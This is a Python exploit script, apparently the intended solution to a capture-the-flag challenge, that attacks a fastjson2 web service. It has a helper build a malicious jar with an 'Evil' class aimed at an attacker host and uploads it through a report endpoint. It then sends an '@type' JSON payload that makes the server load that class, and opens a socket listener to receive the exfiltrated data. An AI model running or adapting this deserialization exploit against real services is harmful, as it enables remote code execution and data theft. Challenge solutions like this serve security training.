#!/usr/bin/env python3
"""预期解法：ascii-jar -> GBK 脏写入 -> fastjson2 jar:http 自拉取 -> 外带。"""
import argparse
import json
import os
import socket
import subprocess
import sys
import threading
import urllib.parse
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "tools"))
from solve_suffix import solve as solve_suffix  # noqa: E402


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://localhost:1313")
    ap.add_argument("--id", default="a1")
    ap.add_argument("--host", required=True, help="外带监听地址（从目标容器视角可达）")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--listen-port", type=int, default=None,
                    help="本地监听端口，默认与 --port 相同（走隧道时单独指定）")
    args = ap.parse_args()

    suffix = solve_suffix(args.id)
    full_id = args.id + suffix
    class_name = f"jar:file:/tmp/reports/{full_id}!/Evil"
    type_name = f"jar:file:.tmp.reports.{full_id}!.Evil"
    payload = os.path.join(HERE, "tools", "work", f"{args.id}.jar")
    os.makedirs(os.path.dirname(payload), exist_ok=True)

    subprocess.check_call(
        [sys.executable, os.path.join(HERE, "tools", "make_payload.py"),
         "--host", args.host, "--port", str(args.port),
         "--url", class_name, "--out", payload])

    data = open(payload, "rb").read().decode("latin-1")
    body = json.dumps({"id": full_id, "content": data}).encode()
    request = urllib.request.Request(
        args.base + "/api/report", data=body,
        headers={"Content-Type": "application/json"})
    print("[*]", urllib.request.urlopen(request, timeout=10).read().decode())

    received = []

    listen_port = args.listen_port if args.listen_port is not None else args.port

    def listen():
        server = socket.socket()
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(("0.0.0.0", listen_port))
        server.listen(1)
        server.settimeout(30)
        try:
            client, _ = server.accept()
            received.append(client.recv(4096).decode(errors="replace"))
            client.close()
        except Exception as e:
            received.append("ERR:" + str(e))
        finally:
            server.close()

    thread = threading.Thread(target=listen, daemon=True)
    thread.start()

    load_body = json.dumps({"@type": type_name}).encode()
    load_request = urllib.request.Request(
        args.base + "/api/load", data=load_body,
        headers={"Content-Type": "application/json"}, method="POST")
    print("[*]", urllib.request.urlopen(load_request, timeout=20).read().decode())
    thread.join(15)
    print("[+]", received)


if __name__ == "__main__":
    main()
